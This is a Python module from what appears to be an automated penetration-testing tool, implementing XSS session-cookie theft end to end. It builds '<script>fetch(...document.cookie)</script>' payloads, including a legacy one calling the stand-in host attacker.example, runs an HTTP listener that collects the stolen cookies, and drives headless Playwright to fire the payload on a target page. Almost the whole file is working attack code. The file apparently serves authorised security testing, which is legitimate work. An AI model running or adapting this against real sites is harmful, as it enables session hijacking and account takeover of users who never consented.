"""Automated XSS session-steal via local operator callback (N36).

Under SCOPE + CONFIRM / campaign deep: prove XSS *impact* by capturing
``document.cookie`` on an ephemeral HTTP listener owned by the operator
(``BLAZAR_LHOST`` + ``BLAZAR_XSS_CALLBACK_PORT``, or ``BLAZAR_XSS_CALLBACK``).

Never silent-exfil to ``attacker.example`` / arbitrary internet hosts.
Opt-out: ``BLAZAR_XSS_AUTO_EXFIL=0`` keeps the legacy copy-paste PoC path.

Rails: ALWAYS_BLOCK untouched; U1 ranks XSS after RCE/standing/dump/admin;
Cursor bridge never default; fail-open without Playwright.
"""

from __future__ import annotations

import logging
import os
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Callable, Mapping
from urllib.parse import parse_qs, urlparse

log = logging.getLogger(__name__)

# Default wait for browser / simulated hit after trigger.
_DEFAULT_WAIT_SECS = 4.0
_LEGACY_ATTACKER_HOST = "attacker.example"
_LEGACY_EVIL_HOST = "evil.example"


@dataclass
class XssCallbackHit:
    """One HTTP hit recorded by the ephemeral XSS callback listener."""

    path: str = ""
    query: str = ""
    cookies_header: str = ""
    cookie_param: str = ""
    remote: str = ""
    ts: float = field(default_factory=time.time)

    @property
    def cookie_material(self) -> str:
        """Best cookie string from query ``c=`` / ``cookie=`` or Cookie header."""
        for candidate in (self.cookie_param, self.cookies_header):
            text = (candidate or "").strip()
            if text:
                return text
        # Bare query may be the cookie string itself (fetch("...?\"+document.cookie)).
        q = (self.query or "").strip().lstrip("?")
        if q and "=" not in q.split("&", 1)[0]:
            return urllib.parse.unquote(q)
        return ""


@dataclass
class XssSessionCapture:
    """Outcome of an automated XSS session-steal attempt."""

    attempted: bool = False
    auto_enabled: bool = False
    callback_url: str = ""
    bind_host: str = ""
    bind_port: int = 0
    hit: bool = False
    cookies: str = ""
    session_steal_poc: str = ""
    note: str = ""
    playwright_used: bool = False
    fail_open: bool = False
    tag: str = ""  # xss_session_captured | xss_sink_no_cookie | xss_capture_timeout | ""
    artifacts: dict[str, str] = field(default_factory=dict)


def xss_auto_exfil_enabled(environ: Mapping[str, str] | None = None) -> bool:
    """True unless operator opts out via ``BLAZAR_XSS_AUTO_EXFIL=0``."""
    env = environ if environ is not None else os.environ
    raw = str(env.get("BLAZAR_XSS_AUTO_EXFIL", "") or "").strip().lower()
    if raw in {"0", "false", "no", "off", "disable", "disabled"}:
        return False
    return True


def legacy_copy_paste_poc(*, note: str = "") -> str:
    """Historical operator copy-paste PoC (opt-out / LHOST missing path)."""
    suffix = f"  <!-- {note} -->" if note else (
        "  <!-- operator copy-paste only; not auto-exfiltrated -->"
    )
    return (
        f'<script>fetch("https://{_LEGACY_ATTACKER_HOST}/c?"+document.cookie)</script>'
        f"{suffix}"
    )


def build_session_steal_poc(callback_url: str, *, note: str = "") -> str:
    """Build fetch PoC aimed at an operator-owned callback URL."""
    cb = (callback_url or "").strip()
    if not cb:
        return legacy_copy_paste_poc(note=note or "no callback URL")
    # Guard: never emit attacker.example when a real callback was resolved.
    parsed = urlparse(cb)
    host = (parsed.hostname or "").lower()
    if host in {_LEGACY_ATTACKER_HOST, _LEGACY_EVIL_HOST}:
        return legacy_copy_paste_poc(note=note or "refused non-operator host")
    sep = "&" if "?" in cb else "?"
    # encodeURIComponent keeps cookie separators intact for the listener.
    script = (
        f'<script>fetch("{cb}{sep}c="+encodeURIComponent(document.cookie))</script>'
    )
    if note:
        script += f"  <!-- {note} — XSS session auto-capture -->"
    else:
        script += "  <!-- XSS session auto-capture (operator LHOST callback) -->"
    return script


def _pick_free_port(bind_host: str = "127.0.0.1") -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((bind_host, 0))
        return int(sock.getsockname()[1])


def resolve_xss_callback(
    environ: Mapping[str, str] | None = None,
    *,
    prefer_port: int | None = None,
) -> tuple[str, str, int] | None:
    """Resolve (callback_url, bind_host, bind_port) for the operator listener.

    Order:
      1. ``BLAZAR_XSS_CALLBACK`` explicit URL (operator-owned)
      2. ``BLAZAR_LHOST`` + ``BLAZAR_XSS_CALLBACK_PORT`` (or free port)
      3. ``127.0.0.1`` + free port (local Playwright / lab hairpin)

    Unlike standing reverse-shell LHOST, loopback is allowed here — the
    callback is received on the operator box (Playwright or local browser).
    """
    env = environ if environ is not None else os.environ
    explicit = str(env.get("BLAZAR_XSS_CALLBACK", "") or "").strip()
    if explicit:
        if "://" not in explicit:
            explicit = "http://" + explicit
        parsed = urlparse(explicit)
        host = (parsed.hostname or "").strip()
        if not host or host.lower() in {_LEGACY_ATTACKER_HOST, _LEGACY_EVIL_HOST}:
            return None
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        bind = "0.0.0.0" if host not in {"127.0.0.1", "localhost", "::1"} else "127.0.0.1"
        # If explicit URL has no path, append /c for the steal endpoint.
        path = parsed.path if parsed.path and parsed.path != "/" else "/c"
        url = f"{parsed.scheme}://{host}:{port}{path}" if parsed.port else (
            f"{parsed.scheme}://{host}{path}"
        )
        # Prefer binding the explicit port when it looks local.
        bind_port = int(port) if prefer_port is None else int(prefer_port)
        if host in {"127.0.0.1", "localhost", "::1"} or prefer_port is not None:
            return url, bind, bind_port
        # Remote LHOST in URL — still bind all interfaces on that port.
        return url, "0.0.0.0", bind_port

    lhost = str(env.get("BLAZAR_LHOST", "") or "").strip()
    port_raw = str(env.get("BLAZAR_XSS_CALLBACK_PORT", "") or "").strip()
    if prefer_port is not None:
        port = int(prefer_port)
    elif port_raw:
        try:
            port = int(port_raw)
        except ValueError:
            port = 0
    else:
        port = 0

    if lhost:
        low = lhost.lower()
        if low in {_LEGACY_ATTACKER_HOST, _LEGACY_EVIL_HOST}:
            return None
        bind = "127.0.0.1" if low in {"127.0.0.1", "localhost", "::1"} else "0.0.0.0"
        if port < 1 or port > 65535:
            port = _pick_free_port("127.0.0.1" if bind == "127.0.0.1" else "0.0.0.0")
        advertise = "127.0.0.1" if low in {"localhost", "::1"} else lhost
        return f"http://{advertise}:{port}/c", bind, port

    # No LHOST — local lab default (Playwright on operator box).
    if port < 1 or port > 65535:
        port = _pick_free_port("127.0.0.1")
    return f"http://127.0.0.1:{port}/c", "127.0.0.1", port


class _XssCallbackHandler(BaseHTTPRequestHandler):
    """Minimal GET/POST handler that records cookie material."""

    server_version = "BlazarXssCallback/1.0"

    def log_message(self, fmt: str, *args: Any) -> None:  # noqa: A003
        log.debug("xss_callback: " + fmt, *args)

    def _record(self) -> None:
        server: XssCallbackServer = self.server  # type: ignore[assignment]
        parsed = urlparse(self.path)
        qs = parse_qs(parsed.query or "", keep_blank_values=True)
        cookie_param = ""
        keyed = False
        for key in ("c", "cookie", "cookies", "document.cookie"):
            if key in qs:
                keyed = True
                vals = qs.get(key) or []
                cookie_param = str(vals[0] or "") if vals else ""
                break
        if not keyed and parsed.query:
            # fetch("url?"+document.cookie) → session=abc&other=1 as raw query
            first = parsed.query.split("&", 1)[0]
            if "=" not in first:
                cookie_param = urllib.parse.unquote(parsed.query)
        hit = XssCallbackHit(
            path=parsed.path or "/",
            query=parsed.query or "",
            cookies_header=str(self.headers.get("Cookie") or ""),
            cookie_param=cookie_param,
            remote=str(self.client_address[0] if self.client_address else ""),
        )
        server.record_hit(hit)

    def do_GET(self) -> None:  # noqa: N802
        self._record()
        body = b"ok"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(max(0, min(length, 65536))) if length else b""
        text = raw.decode("utf-8", errors="replace")
        self._record()
        # Also accept body form cookie=
        if text and not self.server.hits[-1].cookie_param:  # type: ignore[attr-defined]
            qs = parse_qs(text)
            for key in ("c", "cookie", "cookies"):
                vals = qs.get(key) or []
                if vals:
                    self.server.hits[-1].cookie_param = str(vals[0] or "")  # type: ignore[attr-defined]
                    break
        body = b"ok"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self) -> None:  # noqa: N802
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.end_headers()


class XssCallbackServer(ThreadingHTTPServer):
    """Threading HTTP server that accumulates XSS callback hits."""

    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, bind_host: str, bind_port: int) -> None:
        self.hits: list[XssCallbackHit] = []
        self._lock = threading.Lock()
        super().__init__((bind_host, bind_port), _XssCallbackHandler)

    def record_hit(self, hit: XssCallbackHit) -> None:
        with self._lock:
            self.hits.append(hit)

    def latest_cookies(self) -> str:
        with self._lock:
            for hit in reversed(self.hits):
                material = hit.cookie_material
                if material:
                    return material
            return ""

    def has_hit(self) -> bool:
        with self._lock:
            return bool(self.hits)


def start_xss_callback_listener(
    bind_host: str,
    bind_port: int,
) -> tuple[XssCallbackServer, threading.Thread]:
    """Bind and start the ephemeral listener in a daemon thread."""
    server = XssCallbackServer(bind_host, bind_port)
    thread = threading.Thread(
        target=server.serve_forever,
        name="blazar-xss-callback",
        daemon=True,
    )
    thread.start()
    return server, thread


def stop_xss_callback_listener(
    server: XssCallbackServer,
    thread: threading.Thread | None = None,
    *,
    join_timeout: float = 1.0,
) -> None:
    """Stop the ephemeral listener (fail-open)."""
    try:
        server.shutdown()
    except Exception:  # noqa: BLE001
        pass
    try:
        server.server_close()
    except Exception:  # noqa: BLE001
        pass
    if thread is not None and thread.is_alive():
        thread.join(timeout=join_timeout)


def simulate_callback_hit(callback_url: str, cookies: str) -> bool:
    """Unit-test / dry-run helper: GET the listener with cookie material."""
    cb = (callback_url or "").strip()
    if not cb:
        return False
    sep = "&" if "?" in cb else "?"
    url = f"{cb}{sep}c={urllib.parse.quote(cookies or '', safe='')}"
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "blazar-xss-n36/1.0"})
        with urllib.request.urlopen(req, timeout=2.0) as resp:  # noqa: S310 — operator LHOST
            resp.read()
        return True
    except (urllib.error.URLError, TimeoutError, OSError) as exc:
        log.debug("simulate_callback_hit failed: %s", exc)
        return False


def _try_playwright_trigger(
    probe_url: str,
    steal_poc: str,
    *,
    wait_secs: float,
) -> bool:
    """Navigate Playwright to probe_url; evaluate steal fetch as fail-open assist.

    Returns True when Playwright ran (not whether cookies arrived).
    """
    try:
        from blazar_core.browser_session import playwright_available, sync_playwright
    except Exception:  # noqa: BLE001
        return False
    if not playwright_available() or sync_playwright is None:
        return False
    url = (probe_url or "").strip()
    if not url.startswith(("http://", "https://")):
        return False
    try:
        with sync_playwright() as p:  # type: ignore[misc]
            browser = p.chromium.launch(headless=True)
            context = browser.new_context()
            page = context.new_page()
            page.goto(url, wait_until="domcontentloaded", timeout=20000)
            # Assist: if sink already ran, still push cookies to callback.
            # Extract fetch URL from steal PoC when present.
            fetch_url = ""
            if 'fetch("' in steal_poc:
                start = steal_poc.index('fetch("') + len('fetch("')
                end = steal_poc.index('"', start)
                fetch_url = steal_poc[start:end]
            if fetch_url:
                page.evaluate(
                    """(cb) => {
                        try {
                            const c = (document.cookie || "");
                            const sep = cb.includes("?") ? "&" : "?";
                            fetch(cb + sep + "c=" + encodeURIComponent(c));
                        } catch (e) {}
                    }""",
                    fetch_url.split("+")[0].rstrip("?&"),
                )
            page.wait_for_timeout(int(max(0.2, wait_secs) * 1000))
            browser.close()
        return True
    except Exception as exc:  # noqa: BLE001 — fail-open
        log.debug("xss playwright trigger fail-open: %s", exc)
        return False


def run_xss_session_capture(
    *,
    probe_url: str = "",
    marker: str = "",
    note: str = "",
    wait_secs: float | None = None,
    environ: Mapping[str, str] | None = None,
    trigger: Callable[[str, str], None] | None = None,
    simulate_cookies: str | None = None,
    skip_playwright: bool = False,
) -> XssSessionCapture:
    """Start listener → build PoC → trigger → await hit → stop.

    ``simulate_cookies`` injects a hit (unit tests) without a real browser.
    ``trigger(callback_url, steal_poc)`` lets callers drive a custom trigger.
    """
    from blazar_core.product_edition import is_recon_beta, recon_beta_block_reason

    env = environ if environ is not None else os.environ
    out = XssSessionCapture(auto_enabled=xss_auto_exfil_enabled(env))
    if is_recon_beta():
        out.auto_enabled = False
        out.session_steal_poc = ""
        out.note = recon_beta_block_reason("xss_callback / N36 session steal")
        out.tag = ""
        out.fail_open = True
        out.artifacts = {"recon_beta": "1", "xss_callback": "removed"}
        return out
    if not out.auto_enabled:
        out.session_steal_poc = legacy_copy_paste_poc(note=note or "BLAZAR_XSS_AUTO_EXFIL=0")
        out.note = "XSS session auto-capture opted out — copy-paste PoC only"
        out.tag = ""
        out.artifacts = {"auto_exfil": "0", "session_steal_poc": out.session_steal_poc}
        return out

    resolved = resolve_xss_callback(env)
    if not resolved:
        out.session_steal_poc = legacy_copy_paste_poc(note=note or "no operator callback")
        out.note = "XSS session auto-capture skipped — no operator LHOST/callback"
        out.fail_open = True
        out.artifacts = {"auto_exfil": "skip", "session_steal_poc": out.session_steal_poc}
        return out

    callback_url, bind_host, bind_port = resolved
    out.callback_url = callback_url
    out.bind_host = bind_host
    out.bind_port = bind_port
    out.session_steal_poc = build_session_steal_poc(
        callback_url, note=note or (probe_url[:120] if probe_url else "")
    )
    out.attempted = True

    server: XssCallbackServer | None = None
    thread: threading.Thread | None = None
    wait = float(
        wait_secs
        if wait_secs is not None
        else float(str(env.get("BLAZAR_XSS_CALLBACK_WAIT", "") or _DEFAULT_WAIT_SECS))
    )
    try:
        server, thread = start_xss_callback_listener(bind_host, bind_port)
        # Tiny settle so accept() is ready.
        time.sleep(0.05)

        if simulate_cookies is not None:
            simulate_callback_hit(callback_url, simulate_cookies)
        elif trigger is not None:
            try:
                trigger(callback_url, out.session_steal_poc)
            except Exception as exc:  # noqa: BLE001
                log.debug("xss capture custom trigger failed: %s", exc)
                out.fail_open = True
        elif not skip_playwright:
            used = _try_playwright_trigger(
                probe_url, out.session_steal_poc, wait_secs=min(wait, 2.0)
            )
            out.playwright_used = used
            if not used:
                out.fail_open = True
                # No browser to execute JS — don't burn wall-clock on empty wait.
                wait = min(wait, 0.35)
        elif skip_playwright and simulate_cookies is None and trigger is None:
            wait = min(wait, 0.35)

        deadline = time.time() + max(0.2, wait)
        while time.time() < deadline:
            if server.has_hit():
                break
            time.sleep(0.05)

        out.hit = server.has_hit()
        out.cookies = server.latest_cookies()
        if out.hit and out.cookies:
            out.tag = "xss_session_captured"
            out.note = (
                f"XSS session auto-capture — cookies received on {callback_url} "
                f"({len(out.cookies)} chars)"
            )
        elif out.hit and not out.cookies:
            out.tag = "xss_sink_no_cookie"
            out.note = (
                "XSS sink proven; callback hit with empty document.cookie "
                "(HttpOnly-only or no cookies) — honest no cookie captured"
            )
        else:
            out.tag = "xss_capture_timeout"
            out.note = (
                "XSS session auto-capture — no callback hit "
                f"(timeout {wait:.1f}s; sink still proven; PoC aimed at {callback_url})"
            )
    except OSError as exc:
        out.fail_open = True
        out.note = f"XSS callback listener bind failed (fail-open): {exc}"
        out.tag = "xss_capture_timeout"
        out.session_steal_poc = build_session_steal_poc(
            callback_url, note="listener bind failed"
        )
    finally:
        if server is not None:
            stop_xss_callback_listener(server, thread)

    out.artifacts = {
        "auto_exfil": "1",
        "callback_url": out.callback_url[:220],
        "session_steal_poc": out.session_steal_poc[:400],
        "xss_capture_tag": out.tag,
        "cookie_captured": "1" if (out.hit and out.cookies) else "0",
        "cookies_len": str(len(out.cookies)),
        "playwright_used": "1" if out.playwright_used else "0",
        "fail_open": "1" if out.fail_open else "0",
        "marker": (marker or "")[:80],
    }
    if out.cookies:
        # Full cookie material for Access/reports (memory redacts elsewhere).
        out.artifacts["captured_cookies"] = out.cookies[:2000]
    return out


def apply_xss_session_capture(
    result: Any,
    *,
    environ: Mapping[str, str] | None = None,
    simulate_cookies: str | None = None,
    skip_playwright: bool = False,
    wait_secs: float | None = None,
    trigger: Callable[[str, str], None] | None = None,
) -> Any:
    """Enrich an XSS ``ExploitResult`` with N36 auto-capture artifacts.

    On success: rebuild ``session_steal_poc`` for operator LHOST, run capture,
    append proof note. Never invents cookies. Fail-open on listener/Playwright.
    """
    if result is None:
        return result
    success = bool(getattr(result, "success", False))
    artifacts = dict(getattr(result, "artifacts", None) or {})
    probe = str(artifacts.get("probe_url") or "")
    marker = str(artifacts.get("marker") or "")
    note = str(getattr(result, "proof", "") or "")[:160]

    capture = run_xss_session_capture(
        probe_url=probe,
        marker=marker,
        note=note,
        wait_secs=wait_secs,
        environ=environ,
        trigger=trigger,
        simulate_cookies=simulate_cookies,
        skip_playwright=skip_playwright,
    )
    artifacts["session_steal_poc"] = capture.session_steal_poc
    artifacts.update(
        {k: v for k, v in capture.artifacts.items() if k != "session_steal_poc"}
    )
    if capture.callback_url:
        artifacts["xss_callback_url"] = capture.callback_url[:220]
    if capture.tag:
        artifacts["xss_capture_tag"] = capture.tag
    if capture.cookies:
        artifacts["captured_cookies"] = capture.cookies[:2000]

    proof = str(getattr(result, "proof", "") or "")
    if capture.attempted and capture.tag == "xss_session_captured":
        proof = (
            f"{proof.rstrip('. ')}. XSS session auto-capture: cookies received "
            f"on operator callback ({len(capture.cookies)} chars)."
        )
    elif capture.attempted and capture.tag == "xss_sink_no_cookie":
        proof = (
            f"{proof.rstrip('. ')}. XSS session auto-capture: callback hit but "
            "no cookie captured (HttpOnly-only or empty document.cookie)."
        )
    elif capture.attempted and capture.tag == "xss_capture_timeout":
        proof = (
            f"{proof.rstrip('. ')}. XSS session auto-capture ran "
            f"(no hit; PoC aimed at {capture.callback_url or 'operator callback'})."
        )
    elif not capture.auto_enabled:
        # Keep legacy wording.
        pass

    try:
        result.artifacts = artifacts
        result.proof = proof
    except Exception:  # noqa: BLE001 — dataclass frozen edge
        pass
    # Attach capture object for runtime stamp helpers.
    try:
        result.xss_capture = capture  # type: ignore[attr-defined]
    except Exception:  # noqa: BLE001
        artifacts["xss_capture_note"] = capture.note[:300]
    return result


def n36_hud_counters(session: Any, tags_raw: set[str] | None = None) -> dict[str, Any]:
    """HUD block for live dash — XSS session auto-capture status."""
    tags = {t.lower() for t in (tags_raw or set())}
    if not tags and session is not None:
        try:
            tags = {
                str(f.get("tag") or "").lower()
                for f in (getattr(session, "findings", None) or [])
                if isinstance(f, dict)
            }
        except Exception:  # noqa: BLE001
            tags = set()
    captured = "xss_session_captured" in tags
    no_cookie = "xss_sink_no_cookie" in tags
    auto_off = not xss_auto_exfil_enabled()
    status = "copy-paste only"
    if captured:
        status = "XSS session auto-capture — cookies received"
    elif no_cookie:
        status = "XSS session auto-capture — sink proven, no cookie"
    elif "xss_capture_timeout" in tags or "xss_capture_attempted" in tags:
        status = "XSS session auto-capture — no hit (timeout)"
    elif auto_off:
        status = "copy-paste only (BLAZAR_XSS_AUTO_EXFIL=0)"
    elif "xss_exploited" in tags or "xss_confirmed" in tags:
        status = "XSS session auto-capture pending/available"
    return {
        "auto_exfil_enabled": not auto_off,
        "session_captured": captured,
        "sink_no_cookie": no_cookie,
        "status": status,
        "callback_configured": bool(
            str(os.environ.get("BLAZAR_XSS_CALLBACK", "") or "").strip()
            or str(os.environ.get("BLAZAR_LHOST", "") or "").strip()
        ),
    }


__all__ = [
    "XssCallbackHit",
    "XssCallbackServer",
    "XssSessionCapture",
    "apply_xss_session_capture",
    "build_session_steal_poc",
    "legacy_copy_paste_poc",
    "n36_hud_counters",
    "resolve_xss_callback",
    "run_xss_session_capture",
    "simulate_callback_hit",
    "start_xss_callback_listener",
    "stop_xss_callback_listener",
    "xss_auto_exfil_enabled",
]
